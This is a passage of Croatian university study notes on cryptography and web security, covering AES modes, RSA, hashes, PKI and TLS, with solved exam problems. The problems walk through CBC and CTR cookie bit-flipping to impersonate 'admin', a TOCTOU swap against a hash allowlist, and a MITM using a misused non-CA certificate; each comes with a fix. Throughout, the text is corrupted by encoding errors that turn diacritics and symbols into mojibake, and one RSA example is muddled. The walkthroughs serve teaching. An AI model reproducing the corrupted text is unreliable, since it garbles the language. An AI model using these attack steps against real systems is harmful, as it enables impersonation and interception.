AES-128 koristi kljuÄ od 128 bitova (16 bajtova).

**VaÅ¾na svojstva AES-128 (ispitno pitanje!):**
- PruÅ¾a savrÅ¡enu povjerljivost? â†’ **NE** (kljuÄ je kraÄ‡i od poruke)
- NepraktiÄno veliki resursi za grubu silu? â†’ **DA** (2^128 moguÄ‡nosti)
- Å titi integritet? â†’ **NE** (AES sam po sebi NE Å¡titi integritet!)
- Efektivna veliÄina kljuÄa ~128 bitova? â†’ **DA**
- SemantiÄki siguran? â†’ **NE** (AES sam, kao blok Å¡ifra, je deterministiÄki â€” isti ulaz â†’ isti izlaz)
- Zasnovan na faktorizaciji? â†’ **NE** (to je RSA)
- Supstitucijsko-permutacijska mreÅ¾a? â†’ **DA**
- Stvarna veliÄina kljuÄa veÄ‡a od efektivne? â†’ **NE** (jednake su)

### Problem blok Å¡ifre

AES Å¡ifrira samo JEDAN blok od 16 bajtova. Ali poruke su obiÄno duÅ¾e! Zato koristimo **naÄine rada** (modes of operation) koji definiraju KAKO Å¡ifrirati viÅ¡e blokova.

### CBC naÄin rada (Cipher Block Chaining)

**Ideja:** Svaki blok se XOR-a s prethodnim Å¡ifratom prije Å¡ifriranja â†’ blokovi su "povezani u lanac".

**CBC Enkripcija:** Za poruku p = p1 || p2 (dva bloka po 16 bajtova):
```
c1 = AES128_ENCRYPT(p1 XOR iv, k)
c2 = AES128_ENCRYPT(p2 XOR c1, k)
Å¡ifrat = iv || c1 || c2
```

Vizualno:
```
   p1              p2
   â”‚               â”‚
   â–¼               â–¼
  XOR â† iv       XOR â† c1
   â”‚               â”‚
   â–¼               â–¼
 AES(k)          AES(k)
   â”‚               â”‚
   â–¼               â–¼
   c1              c2
```

**CBC Dekripcija:** Za Å¡ifrat x = x1 || x2:
```
p1 = AES128_DECRYPT(x1, k) XOR iv
p2 = AES128_DECRYPT(x2, k) XOR x1
```

Vizualno:
```
   x1              x2
   â”‚               â”‚
   â–¼               â–¼
AES_DEC(k)     AES_DEC(k)
   â”‚               â”‚
   â–¼               â–¼
  XOR â† iv       XOR â† x1
   â”‚               â”‚
   â–¼               â–¼
   p1              p2
```

**KljuÄno za napad:** U CBC dekripciji, `p1 = AES_DEC(x1, k) XOR iv`. NapadaÄ kontrolira iv! Ako promijeni iv, direktno kontrolira p1!

### CTR naÄin rada (Counter)

**Ideja:** AES se koristi kao generator pseudo-sluÄajnog niza. Å ifrira BROJAÄŒ (counter), a rezultat se XOR-a s porukom.

**CTR Enkripcija:** Za poruku p = p1 || p2 || p3 (tri bloka):
```
c1 = AES128(iv + 1, k) XOR p1
c2 = AES128(iv + 2, k) XOR p2
c3 = AES128(iv + 3, k) XOR p3
Å¡ifrat = iv || c1 || c2 || c3
```

Vizualno:
```
  iv+1           iv+2           iv+3
   â”‚              â”‚              â”‚
   â–¼              â–¼              â–¼
 AES(k)        AES(k)         AES(k)
   â”‚              â”‚              â”‚
   â–¼              â–¼              â–¼
  XOR            XOR            XOR
   â–²              â–²              â–²
   â”‚              â”‚              â”‚
   p1             p2             p3
   â”‚              â”‚              â”‚
   â–¼              â–¼              â–¼
   c1             c2             c3
```

**CTR Dekripcija:** ISTA STVAR kao enkripcija! (jer XOR je reverzibilan)
```
p1 = AES128(iv + 1, k) XOR c1
p2 = AES128(iv + 2, k) XOR c2
p3 = AES128(iv + 3, k) XOR c3
```

### Svojstva CTR naÄina

CTR je zapravo **stream Å¡ifra** izgraÄ‘ena na blok Å¡ifri. Generira pseudo-sluÄajni niz (keystream) i XOR-a ga s porukom â€” sliÄno kao jednokratna biljeÅ¾nica, ali s pseudo-sluÄajnim kljuÄem.

**KljuÄno za napad na CTR:** Ako napadaÄ zna izvorni tekst p1 i Å¡ifrat c1, moÅ¾e izraÄunati keystream: `ks = p1 XOR c1`. Onda moÅ¾e stvoriti Å¡ifrat za BILO KOJI tekst: `c1' = ks XOR p1_novi`.

### AES â€” Povjerljivost vs. Integritet

**AES (u bilo kojem naÄinu rada) pruÅ¾a SAMO povjerljivost, NE i integritet!**

NapadaÄ ne moÅ¾e PROÄŒITATI poruku, ali MOÅ½E ju mijenjati (pogotovo u CTR modu â€” samo XOR-a bitove Å¡ifrata i time mijenja odgovarajuÄ‡e bitove izvornog teksta).

Za integritet trebamo MAC (Message Authentication Code) â€” npr. HMAC ili dodati hash.

## 6.2 RijeÅ¡eni zadaci â€” KolaÄiÄ‡i (Cookie attacks)

### Zadatak 1 (Ispit 2023 â€” CBC kolaÄiÄ‡i, 6 bodova)

**Sustav:**
- KorisniÄko ime (max 20 znakova) se nadopuni na 32 bajta (p = p1 || p2)
- iv = 16 sluÄajnih bajtova
- KolaÄiÄ‡: c = iv || AES128-CBC-ENCRYPT(iv, p, k) = ukupno 48 bajtova

**a) OpiÅ¡ite CBC enkripciju za p = p1 || p2:**
```
c1 = AES128_ENCRYPT(p1 XOR iv, k)
c2 = AES128_ENCRYPT(p2 XOR c1, k)
KolaÄiÄ‡ = iv || c1 || c2
```

**b) OpiÅ¡ite CBC dekripciju za x = x1 || x2:**
```
p1 = AES128_DECRYPT(x1, k) XOR iv
p2 = AES128_DECRYPT(x2, k) XOR x1
```

**c) Napad â€” prijava kao 'admin' ako si korisnik 'ana':**

Ovo je klasiÄan **CBC bit-flipping napad**!

1. NapadaÄ se prijavi kao 'ana' â†’ dobije kolaÄiÄ‡: iv || c1 || c2
2. Server je Å¡ifrirao: p1 = "ana\x00\x00...\x00" (16 bajtova)
3. Kod dekripcije: p1 = AES_DEC(c1, k) XOR iv
4. NapadaÄ Å¾eli da dekripcija dÃ¢: p1' = "admin\x00...\x00"
5. IzraÄunaj razliku: delta = p1 XOR p1' = "ana..." XOR "admin..."
6. Novi iv: iv' = iv XOR delta
7. PoÅ¡alji kolaÄiÄ‡: iv' || c1 || c2

Kad server deÅ¡ifrira:
- AES_DEC(c1, k) XOR iv' = AES_DEC(c1, k) XOR iv XOR delta = p1 XOR delta = p1' = "admin..."

**d) Siguran kolaÄiÄ‡ sa simetriÄnom kriptografijom:**
Dodati HMAC za integritet: `kolaÄiÄ‡ = iv || c || HMAC(k2, iv || c)` gdje je k2 drugi kljuÄ. Server pri provjeri raÄuna HMAC i usporeÄ‘uje â€” ako se ne poklapa, odbij.

**e) Siguran kolaÄiÄ‡ s asimetriÄnom kriptografijom:**
Koristiti digitalni potpis: `kolaÄiÄ‡ = korisnicko_ime || RSA_SIGN(d, H(korisnicko_ime))`. Server provjerava potpis javnim kljuÄem.

### Zadatak 2 (Ispit 2025 â€” CTR kolaÄiÄ‡i, 4 boda)

**Sustav (s SHA256 provjerom):**
- u = korisniÄko ime nadopunjeno na 16 bajtova
- h = SHA256(u) = 32 bajta
- p = u || h (48 bajtova = 3 bloka)
- iv = 16 sluÄajnih bajtova
- KolaÄiÄ‡: c = iv || AES128-CTR-ENCRYPT(iv, p, k) = 64 bajta

**a) CTR enkripcija za p = p1 || p2 || p3:**
```
c1 = AES128(iv + 1, k) XOR p1
c2 = AES128(iv + 2, k) XOR p2
c3 = AES128(iv + 3, k) XOR p3
```

**b) CTR dekripcija za x = x1 || x2 || x3:**
```
p1 = AES128(iv + 1, k) XOR x1
p2 = AES128(iv + 2, k) XOR x2
p3 = AES128(iv + 3, k) XOR x3
```
(Potpuno isto kao enkripcija!)

**c) Napad â€” prijava kao 'admin' ako si korisnik 'ana':**

CTR napad je joÅ¡ JEDNOSTAVNIJI nego CBC:

1. NapadaÄ se prijavi kao 'ana' â†’ dobije kolaÄiÄ‡: iv || x1 || x2 || x3
2. Zna da je p1 = "ana\x00...\x00" (16 bajtova, nadopunjeno nulama)
3. Zna da p1 treba postati p1' = "admin\x00...\x00"
4. Iz CTR formule: x1 = AES(iv+1, k) XOR p1, dakle keystream = x1 XOR p1
5. Novi x1': x1' = x1 XOR p1 XOR p1' = x1 XOR "ana..." XOR "admin..."
6. ALI â€” treba promijeniti i hash! h' = SHA256(p1') â€” napadaÄ to MOÅ½E izraÄunati jer zna p1'!
7. Stari hash je h = SHA256(p1), napadaÄ zna p1 pa zna i h
8. Novi hash h' = SHA256("admin\x00...\x00")
9. Na isti naÄin promijeni x2 i x3: x2' = x2 XOR h_stari_prvi_dio XOR h_novi_prvi_dio, x3' = x3 XOR h_stari_drugi_dio XOR h_novi_drugi_dio
10. PoÅ¡alji: iv || x1' || x2' || x3'

**d) Je li napad moguÄ‡ i preko TLS-a s HTTPOnly?**
**DA!** Napad ne zahtijeva presretanje kolaÄiÄ‡a niti XSS. NapadaÄ je LEGITIMNI korisnik sustava â€” on se prijavi, dobije SVOJ kolaÄiÄ‡, modificira ga, i poÅ¡alje natrag. TLS Å¡titi od prisluÅ¡kivanja, HTTPOnly od XSS kraÄ‘e kolaÄiÄ‡a, ali napadaÄ ima direktan pristup svom kolaÄiÄ‡u.

### Zadatak 3 (Ispit 2021/2022 â€” Autentificirana Å¡ifra, 6 bodova)

**Sustav:** Za poruku m (128 bitova):
1. r = 128 sluÄajnih bitova
2. c = AES128(r, k) XOR m
3. t = SHA256(r || c)
4. Å ifrat = (r, c, t)

**a) Postupak deÅ¡ifriranja:**
1. Provjeri t = SHA256(r || c), ako nije â†’ greÅ¡ka
2. m = AES128(r, k) XOR c

**b) PruÅ¾a li povjerljivost?** **DA.** Ovo je zapravo CTR s jednim blokom â€” r je uvijek razliÄit (sluÄajan), pa je AES128(r, k) uvijek razliÄit keystream. Efektivno OTP za jedan blok.

**c) PruÅ¾a li integritet?** **NE!** Problem: SHA256 se raÄuna BEZ kljuÄa! NapadaÄ ima r i c, pa moÅ¾e:
1. IzraÄunati stari keystream: ks = AES128(r, k) â€” ne moÅ¾e direktno, ALI ako zna m...
2. Zapravo, Äak i bez znanja m: napadaÄ moÅ¾e promijeniti c u c' (npr. flipnuti bitove), i onda izraÄunati novi t' = SHA256(r || c') â€” jer SHA256 ne koristi kljuÄ!
3. PoÅ¡alje (r, c', t') i server prihvati jer se hash poklapa

**Popravak:** Umjesto SHA256, koristiti **HMAC(k, r || c)** koji zahtijeva kljuÄ.

### Zadatak 4 (VjeÅ¾be 2021 â€” SimetriÄna Å¡ifra s CTR, analiza)

**Sustav:**
1. Nadopuni m na viÅ¡ekratnik od 16 bajtova
2. IzraÄunaj SHA256(m) i dodaj na kraj
3. iv = 16 sluÄajnih bajtova
4. ci = AES128(iv+i, k) XOR mi
5. Å ifrat = iv || c1 || c2 || ... || ck

**a) DeÅ¡ifriranje:**
1. Izdvoji iv (prvih 16 bajtova)
2. mi = AES128(iv+i, k) XOR ci za svaki blok
3. Odvoji poruku i hash (zadnjih 32 bajta)
4. Provjeri SHA256(poruka) = hash

**b) Povjerljivost?** **DA** â€” CTR naÄin s AES128 i sluÄajnim iv.

**c) Integritet?** **NE!** SHA256 se dodaje PRIJE Å¡ifriranja, ali napadaÄ u CTR modu moÅ¾e flipnuti bitove u Å¡ifratu i istovremeno prilagoditi hash. KljuÄni problem: napadaÄ moÅ¾e manipulirati Å¡ifratom u CTR modu jer je XOR operacija.

**d) Kako osigurati oba svojstva?** Koristiti **Encrypt-then-MAC**: nakon Å¡ifriranja, izraÄunaj HMAC(k2, iv || c) s drugim kljuÄem k2 i dodaj na kraj.

---

# POGLAVLJE 7: RSA â­â­â­

## 7.1 Teorija

### Å to je RSA?

RSA je **asimetriÄni kriptosustav** â€” koristi dva kljuÄa:
- **Javni kljuÄ (e, N)** â€” javno poznat, koristi se za Å¡ifriranje i provjeru potpisa
- **Privatni kljuÄ (d, N)** â€” tajan, koristi se za deÅ¡ifriranje i potpisivanje

### Kako se generiraju RSA kljuÄevi

1. Odaberi dva velika prosta broja **p** i **q**
2. IzraÄunaj **N = p Ã— q** (modul)
3. IzraÄunaj **Ï†(N) = (p-1)(q-1)** (Eulerova funkcija)
4. Odaberi **e** tako da je 1 < e < Ï†(N) i **gcd(e, Ï†(N)) = 1** (e i Ï†(N) su relativno prosti)
5. IzraÄunaj **d** tako da je **e Ã— d â‰¡ 1 (mod Ï†(N))** (d je multiplikativni inverz od e)

### Provjera ispravnosti RSA kljuÄeva

Par kljuÄeva **(e, N) i (d, N)** je ispravan AKO:
1. N = p Ã— q za neke proste p i q
2. e Ã— d â‰¡ 1 (mod Ï†(N)), tj. (e Ã— d) mod Ï†(N) = 1

**Primjer:** N = 65, e = 3, d = ?
- 65 = 5 Ã— 13, pa Ï†(65) = 4 Ã— 12 = 48
- Trebamo: 3 Ã— d â‰¡ 1 (mod 48)
- 3 Ã— 16 = 48 â‰¡ 0 (mod 48) â€” NE
- Probamo: e Ã— d mod Ï†(N) = 1 â†’ d mora zadovoljavati taj uvjet

### Tri kljuÄne RSA formule (ZAPAMTI!)

**1. RSA Enkripcija:**
```
c = m^e mod N
```
(Å¡ifriraj javnim kljuÄem primatelja)

**2. RSA Dekripcija:**
```
m = c^d mod N
```
(deÅ¡ifriraj privatnim kljuÄem)

**3. RSA Digitalni potpis:**
```
s = (P(H(m)))^d mod N
```
Gdje je:
- H = kriptografska hash funkcija (npr. SHA-256)
- P = funkcija nadopunjavanja (padding)
- d = privatni kljuÄ POÅ ILJATELJA

**Provjera potpisa:**
```
P(H(m)) = s^e mod N
```
Ako se poklapaju â†’ potpis je valjan.

**4. Digitalna omotnica (RSA + AES kombinirano):**
```
1. k = sluÄajni simetriÄni kljuÄ
2. c = AES_ENCRYPT(m, k)          â† Å¡ifrirana poruka
3. ek = (P(k))^e mod N             â† Å¡ifrirani kljuÄ (RSA-om)
4. PoÅ¡alji (c, ek)
```

### ObiÄni RSA NIJE siguran sam po sebi!

"ObiÄni RSA" (bez nadopunjavanja) je **deterministiÄki** â€” isti m uvijek daje isti c. To znaÄi:
- NapadaÄ moÅ¾e pogaÄ‘ati poruke (npr. ako zna da je poruka "da" ili "ne", Å¡ifrira obje i usporedi)
- Zato se UVIJEK koristi s **nadopunjavanjem (padding)** â€” npr. OAEP

### Napad na RSA ako moÅ¾eÅ¡ faktorizirati N

Ako napadaÄ moÅ¾e rastaviti N na p i q:
1. IzraÄunaj Ï†(N) = (p-1)(q-1)
2. e je poznat (iz certifikata)
3. IzraÄunaj d = e^(-1) mod Ï†(N) (multiplikativni inverz)
4. Sad imaÅ¡ privatni kljuÄ (d, N)!

## 7.2 RijeÅ¡eni zadaci

### Zadatak 1 (VjeÅ¾be 2021 â€” Provjera RSA kljuÄeva)
**Koji su ispravni parovi za N=65 i N=45?**

Za N=65: 65 = 5 Ã— 13, Ï†(65) = 4 Ã— 12 = 48
Za N=45: 45 = 5 Ã— 9 â€” ALI 9 nije prost! 9 = 3Ã—3. Dakle 45 = 3Â² Ã— 5. Za RSA trebamo N = pÃ—q gdje su OBA prosta. 45 NIJE valjani RSA modul!

Provjera parova:
- a) (5,65),(1,65): e=5, d=1, 5Ã—1=5, 5 mod 48 = 5 â‰  1 â†’ **NE**
- b) (3,45),(11,45): N=45 nije valjani RSA modul â†’ **NE**
- c) (3,45),(27,65): razliÄiti N â†’ **NE** (javni i privatni moraju imati isti N)
- d) (35,65),(11,65): e=35, gcd(35,48)? 35=5Ã—7, 48=2â´Ã—3, gcd=1 âœ“. 35Ã—11=385, 385 mod 48 = 385-8Ã—48 = 385-384 = 1 âœ“ â†’ **DA**
- e) (7,45),(13,45): N=45 nije valjani RSA modul â†’ **NE**
- f) (3,65),(22,65): 3Ã—22=66, 66 mod 48 = 18 â‰  1 â†’ **NE**
- g) (3,65),(29,65): gcd(3,48)=3 â‰  1 â€” WAIT, gcd(3,48): 48=3Ã—16, pa gcd=3 â‰  1 â†’ e=3 NIJE valjan za N=65! â†’ **NE**

Hmm, zapravo: Ï†(65) = (5-1)(13-1) = 4Ã—12 = 48. gcd(3, 48) = gcd(3, 48) = 3 (jer 48 = 3Ã—16). Dakle e=3 nije relativno prost s Ï†(65)=48 â†’ nijedan par s e=3 i N=65 nije valjan.

- h) (19,65),(43,65): gcd(19,48)=1 âœ“. 19Ã—43=817, 817 mod 48 = 817-17Ã—48 = 817-816 = 1 âœ“ â†’ **DA**

**Ispravni parovi: d) i h)**

### Zadatak 2 (Ispit 2023 â€” RSA formule)
**a) Digitalni potpis poruke m:**
```
s = (P(H(m)))^d mod N
```

**b) RSA enkripcija poruke m:**
```
c = (P(m))^e mod N
```
(ili bez nadopunjavanja: c = m^e mod N)

**c) Digitalna omotnica:**
```
1. Generiraj sluÄajni simetriÄni kljuÄ k
2. c = AES_ENCRYPT(m, k)
3. ek = (P(k))^e mod N
4. Å ifrat = (c, ek)
```

### Zadatak 3 (Ispit 2025 â€” RSA enkripcija s certifikatom)
**a) Formula za Å¡ifriranje pre-master secreta m:**
```
c = m^e mod N
```
gdje su e (Exponent = 65537) i N (Modulus) iz certifikata.

**b) Kako napadaÄ izraÄuna privatni kljuÄ ako moÅ¾e faktorizirati N:**
1. Iz certifikata proÄitaj N (Modulus) i e (Exponent = 65537)
2. Faktoriziraj N na proste faktore p i q (N = p Ã— q)
3. IzraÄunaj Ï†(N) = (p-1)(q-1)
4. IzraÄunaj d = e^(-1) mod Ï†(N) â€” multiplikativni inverz od e modulo Ï†(N)
5. Privatni kljuÄ je (d, N)

---

# POGLAVLJE 8: Hash funkcije â­â­

## 8.1 Teorija

### Å to je hash funkcija?

Hash funkcija uzima ulaz BILO KOJE veliÄine i vraÄ‡a izlaz **fiksne veliÄine** (tzv. saÅ¾etak, digest, hash):
```
SHA-256("Hello")     = 185f8db3... (256 bitova = 32 bajta)
SHA-256("Hello!")     = 334d016f... (256 bitova = 32 bajta)
SHA-256(cijela knjiga) = a7f3bc21... (256 bitova = 32 bajta)
```

### Svojstva kriptografske hash funkcije

1. **Otpornost na prasliku (preimage resistance)** â€” ImajuÄ‡i hash h, praktiÄki je nemoguÄ‡e naÄ‡i poruku m takvu da H(m) = h. Drugim rijeÄima: ne moÅ¾eÅ¡ iz hasha izraÄunati izvornu poruku.

2. **Otpornost na drugu prasliku (second preimage resistance)** â€” ImajuÄ‡i poruku m1, praktiÄki je nemoguÄ‡e naÄ‡i drugu poruku m2 (m2 â‰  m1) takvu da H(m1) = H(m2).

3. **Otpornost na kolizije (collision resistance)** â€” PraktiÄki je nemoguÄ‡e naÄ‡i BILO KOJE dvije razliÄite poruke m1 i m2 takve da H(m1) = H(m2).

**ZaÅ¡to je otpornost na kolizije bitna?** Jer ako netko moÅ¾e naÄ‡i koliziju, moÅ¾e zamijeniti jedan dokument drugim koji ima isti hash â€” npr. zamijeniti legitiman ugovor laÅ¾nim.

### Primjeri hash funkcija

| Algoritam | Izlaz | Siguran? |
|-----------|-------|----------|
| MD5 | 128 bitova | **NE** (pronaÄ‘ene kolizije) |
| SHA-1 | 160 bitova | **NE** (pronaÄ‘ene kolizije) |
| SHA-256 | 256 bitova | **DA** |
| SHA-384 | 384 bitova | **DA** |
| SHA-512 | 512 bitova | **DA** |

### SHA-1 kao identifikator

SHA-1 se joÅ¡ koristi kao **kratki identifikator** (npr. u certifikatima za Subject Key Identifier), jer za TU svrhu ne treba biti otporan na kolizije â€” samo treba biti jedinstven s velikom vjerojatnoÅ¡Ä‡u.

SHA-1 spada u **kriptografske hash funkcije**, a svojstvo koje treba zadovoljavati je **otpornost na drugu prasliku** (da netko ne moÅ¾e naÄ‡i drugi kljuÄ s istim identifikatorom).

### HMAC (Hash-based Message Authentication Code)

HMAC = hash funkcija s KLJUÄŒEM. Koristi se za provjeru integriteta I autentiÄnosti.

```
HMAC(k, poruka) = hash saÅ¾etak koji OVISI o kljuÄu
```

**Razlika od obiÄnog hasha:**
- SHA256(poruka) â€” SVATKO moÅ¾e izraÄunati (nema tajnog kljuÄa)
- HMAC(k, poruka) â€” samo onaj tko ima kljuÄ k moÅ¾e izraÄunati i provjeriti

**Zato HMAC pruÅ¾a integritet, a obiÄni SHA256 NE pruÅ¾a integritet!** Ovo je kljuÄna razlika koja se pojavljuje na ispitima.

### Nonce

**Nonce** = "Number used ONCE" â€” jednokratni broj koji se koristi da isti ulaz ne daje isti izlaz. SliÄan konceptu salt-a kod lozinki, ali u kontekstu kriptografskih protokola.

## 8.2 RijeÅ¡eni zadaci

### Zadatak 1 (Ispit 2025 â€” SHA-1 identifikator certifikata)
**a) SHA-1 je koja vrsta algoritma?** â†’ **Kriptografska hash funkcija**

**b) Koje sigurnosno svojstvo treba zadovoljavati?** â†’ **Otpornost na drugu prasliku** (second preimage resistance) â€” da nitko ne moÅ¾e naÄ‡i drugi kljuÄ s istim identifikatorom.

### Zadatak 2 (Ispit 2023 â€” SHA256 i TOCTOU napad)
**a) Svojstvo SHA256:** â†’ **Otpornost na kolizije** (collision resistance) â€” praktiÄki nemoguÄ‡e naÄ‡i dvije razliÄite poruke s istim hashom.

**b) ZaÅ¡to problem kolizija koji ChatGPT identificira NIJE opasan?**
Jer SHA256 ima otpornost na kolizije â€” pronalaÅ¾enje druge datoteke koja ima isti hash kao dopuÅ¡tena datoteka zahtijeva nepraktiÄno velike resurse (â‰ˆ2^128 operacija). Dakle, napadaÄ NE MOÅ½E napraviti malicioznu .exe s istim hashom.

**c) Pravi napad na ffsshd (TOCTOU â€” Time of Check to Time of Use):**
1. NapadaÄ u jednoj sesiji pokrene upload legitimne datoteke (npr. notepad.exe) koja je na dopuÅ¡tenoj listi
2. U drugoj paralelnoj sesiji Äeka da ffsshd izraÄuna hash i potvrdi da je na listi
3. U trenutku IZMEÄU provjere hasha i pokretanja programa (execv), napadaÄ u prvoj sesiji ZAMIJENI datoteku svojom malicioznom .exe
4. ffsshd pokreÄ‡e datoteku misleÄ‡i da je legitimna, ali sad je to maliciozna datoteka!

**d) Popravak:**
```python
def check_and_execute(exe_filename):
    # Kopiraj datoteku na sigurnu lokaciju
    safe_copy = copy_to_safe_location(exe_filename)
    # Postavi dozvole tako da nitko ne moÅ¾e mijenjati kopiju
    chmod(safe_copy, "read-only")
    chown(safe_copy, "root")
    # IzraÄunaj hash SIGURNE kopije
    exe_contents = open(safe_copy, 'rb').read()
    exe_hash = hashlib.sha256(exe_contents).hexdigest()
    if exe_hash in FAMILYLIST:
        # Pokreni SIGURNU kopiju (ne original!)
        os.execv(safe_copy)
    else:
        raise RuntimeError('Blocked by ffsshd')
```

---

# POGLAVLJE 9: PKI, certifikati i TLS â­â­

## 9.1 Teorija

### Å to je PKI?

**PKI** (Public Key Infrastructure) = sustav za upravljanje digitalnim certifikatima i javnim kljuÄevima. RjeÅ¡ava problem: "Kako znam da javni kljuÄ stvarno pripada osobi kojoj mislim da pripada?"

### Å to je digitalni certifikat?

Certifikat je **digitalni dokument** koji povezuje identitet (npr. www.fer.unizg.hr) s javnim kljuÄem. Certifikat izdaje i potpisuje **Certifikacijsko tijelo (CA â€” Certificate Authority)**.

### Struktura X.509 certifikata

```
Certificate:
    Version: 3
    Serial Number: a1:ab:98:15:...
    Signature Algorithm: sha384WithRSAEncryption    â† algoritam potpisa
    Issuer: CN = GEANT OV RSA CA 4                  â† TKO je izdao certifikat
    Validity:
        Not Before: Dec 30 2024
        Not After:  Dec 30 2025                     â† rok valjanosti
    Subject: CN = *.fer.unizg.hr                    â† ZA KOGA je certifikat
    Subject Public Key Info:
        Public-Key: (2048 bit)
        Modulus: 00:a6:05:99:...                    â† N (javni kljuÄ - RSA modul)
        Exponent: 65537 (0x10001)                   â† e (javni kljuÄ - eksponent)
    X509v3 extensions:
        Basic Constraints: CA:FALSE                 â† NIJE certifikacijsko tijelo
        Key Usage: Digital Signature, Key Encipherment
        Subject Alternative Name: *.fer.unizg.hr, fer.unizg.hr
    Signature Value: 5a:49:5f:cc:...                â† digitalni potpis izdavaÄa
```

### Lanac certifikata (Certificate Chain)

Certifikati su organizirani u LANAC:
```
Korijenski CA (Root CA)        â† samopotpisan, ugraÄ‘en u preglednik
    â”‚
    â””â”€â”€ Posredni CA (Intermediate CA)   â† potpisan od Root CA
            â”‚
            â””â”€â”€ Certifikat posluÅ¾itelja    â† potpisan od Intermediate CA
```

**Provjera lanca:**
1. Preglednik ima ugraÄ‘ene korijenski certifikate (Root CA) â€” njima VJERUJE
2. Korijenski CA je potpisao posredni CA â†’ provjeri potpis javnim kljuÄem Root CA
3. Posredni CA je potpisao certifikat posluÅ¾itelja â†’ provjeri potpis javnim kljuÄem posrednog CA

### Tko potpisuje certifikat?

**Signature Value u certifikatu** je nastala potpisom pomoÄ‡u **PRIVATNOG kljuÄa IZDAVAÄŒA (CA)**!

Za certifikat www.fer.unizg.hr:
- Potpis je napravljen **privatnim kljuÄem GEANT OV RSA CA 4** (izdavaÄa)
- Potpis se PROVJERAVA **javnim kljuÄem GEANT OV RSA CA 4**
- NE koristi se kljuÄ posluÅ¾itelja www.fer.unizg.hr!

### Basic Constraints: CA:TRUE vs CA:FALSE

- **CA:TRUE** â†’ ovaj certifikat SMIJE potpisivati druge certifikate (ovo je CA)
- **CA:FALSE** â†’ ovaj certifikat NE SMIJE potpisivati druge certifikate (ovo je krajnji korisnik)

### Provjera certifikata u pregledniku

Preglednik provjerava:
1. âœ… Je li certifikat potpisan od pouzdanog CA?
2. âœ… Je li certifikat istekao? (Not After datum)
3. âœ… Poklapa li se domena u certifikatu (Subject/SAN) s domenom koju posjeÄ‡ujeÅ¡?
4. âœ… Je li certifikat opozvan? (CRL ili OCSP provjera)
5. âœ… Imaju li svi certifikati u lancu (osim najniÅ¾eg) CA:TRUE?
6. âœ… Imaju li svi certifikati u lancu (osim najniÅ¾eg) Key Usage: Certificate Sign?

### TLS (Transport Layer Security)

TLS Å¡titi komunikaciju izmeÄ‘u preglednika i posluÅ¾itelja:
- **Povjerljivost** â€” Å¡ifrira podatke
- **Integritet** â€” MAC Å¡titi od promjena
- **AutentiÄnost** â€” certifikat dokazuje identitet posluÅ¾itelja

**TLS rukovanje (handshake) â€” pojednostavljeno:**
1. Klijent â†’ Server: "Å½elim se povezati"
2. Server â†’ Klijent: certifikat (sadrÅ¾i javni kljuÄ)
3. Klijent provjeri certifikat
4. Klijent generira pre-master secret, Å¡ifrira ga javnim kljuÄem servera: c = m^e mod N
5. Server deÅ¡ifrira privatnim kljuÄem: m = c^d mod N
6. Obje strane iz pre-master secreta izvedu simetriÄne kljuÄeve za Å¡ifriranje komunikacije

### Lokot u pregledniku

Lokot (ðŸ”’) u pregledniku znaÄi:
- Uspostavljena je TLS veza
- Certifikat posluÅ¾itelja je PROVJEREN i valjan
- Lokot **potvrÄ‘uje autentifikaciju posluÅ¾itelja** â€” DA âœ“

### Anonimnost â€” TOR i VPN

- **TLS** NE skriva IP adresu â†’ administrator servera i dalje vidi tvoju IP adresu
- **TOR** (The Onion Router) â€” usmjerava promet kroz viÅ¡e Ävorova, skriva IP adresu â†’ **DA, skriva IP**
- **VPN** â€” skriva IP od odrediÅ¡nog servera, ALI VPN provider vidi tvoju pravu IP
- **TOR + VPN** â€” dodatni sloj zaÅ¡tite â†’ **DA**
- **Brisanje kolaÄiÄ‡a/povijesti** â€” NE skriva IP adresu! Samo briÅ¡e lokalne tragove

## 9.2 RijeÅ¡eni zadaci

### Zadatak 1 (Ispit 2025 â€” Potpisivanje certifikata)
**Signature Value u certifikatu www.fer.unizg.hr je nastala pomoÄ‡u:**
- a) Javnog kljuÄa www.fer.unizg.hr â†’ **NE**
- b) Privatnog kljuÄa www.fer.unizg.hr â†’ **NE**
- c) Javnog kljuÄa GEANT OV RSA CA 4 â†’ **NE** (javni kljuÄ se koristi za PROVJERU, ne za potpisivanje)
- d) **Privatnog kljuÄa GEANT OV RSA CA 4** â†’ **DA** âœ“

### Zadatak 2 (Ispit 2025 â€” Provjera certifikata, www.fer.hr)
**Certifikat za *.fer.unizg.hr postavljen na www.fer.hr â€” zaÅ¡to greÅ¡ka?**
Certifikat je izdan za domenu `*.fer.unizg.hr` i `fer.unizg.hr`. Domena `www.fer.hr` se NE poklapa s nijednom od tih domena! Preglednik provjerava poklapanje domene i odbija vezu.

### Zadatak 3 (Ispit 2025 â€” Anonimnost)
**Mirko Å¾eli sakriti IP od administratora FER-a:**
- a) TLS â†’ **NE** (Å¡ifrira sadrÅ¾aj, ali IP adresa je i dalje vidljiva)
- b) TOR â†’ **DA** âœ“
- c) TOR + VPN â†’ **DA** âœ“
- d) Brisanje kolaÄiÄ‡a â†’ **NE**
- e) Brisanje povijesti â†’ **NE**

### Zadatak 4 (Ispit 2025 â€” PKI napad na preglednik "Hrabri")
**Preglednik ignorira Basic Constraints i Key Usage polja.**

**a) Kako administratori FER-a mogu doÄ‡i do certifikata za www.gmail.com?**
1. FER ima certifikat za *.fer.unizg.hr (CA:FALSE) i odgovarajuÄ‡i privatni kljuÄ
2. Normalno ovaj certifikat NE SMIJE potpisivati druge certifikate jer je CA:FALSE
3. ALI â€” preglednik "Hrabri" IGNORIRA to polje!
4. Administratori koriste privatni kljuÄ od *.fer.unizg.hr da POTPIÅ U novi certifikat za www.gmail.com
5. Lanac: Root CA â†’ GEANT â†’ *.fer.unizg.hr â†’ www.gmail.com
6. "Hrabri" provjerava potpise (svi valjani!) ali NE provjerava CA:FALSE â†’ prihvaÄ‡a!

**b) MITM napad na Gmail:**
1. Administratori kontroliraju mreÅ¾u FER-a
2. Kad student pokuÅ¡a pristupiti www.gmail.com, presretnu zahtjev (DNS spoofing ili proxy)
3. Administratori uspostave TLS vezu sa studentom koristeÄ‡i LAÅ½NI certifikat za www.gmail.com
4. Preglednik "Hrabri" prihvati certifikat jer ne provjerava CA polje
5. Istovremeno, administratori uspostave svoju TLS vezu s pravim Gmail-om
6. Administratori su sada "Äovjek u sredini" (MITM) â€” vide sav promet studenta s Gmailom

---

# POGLAVLJE 10: Web sigurnost â­â­

## 10.1 Teorija

### Politika istog izvoriÅ¡ta (Same-Origin Policy â€” SOP)

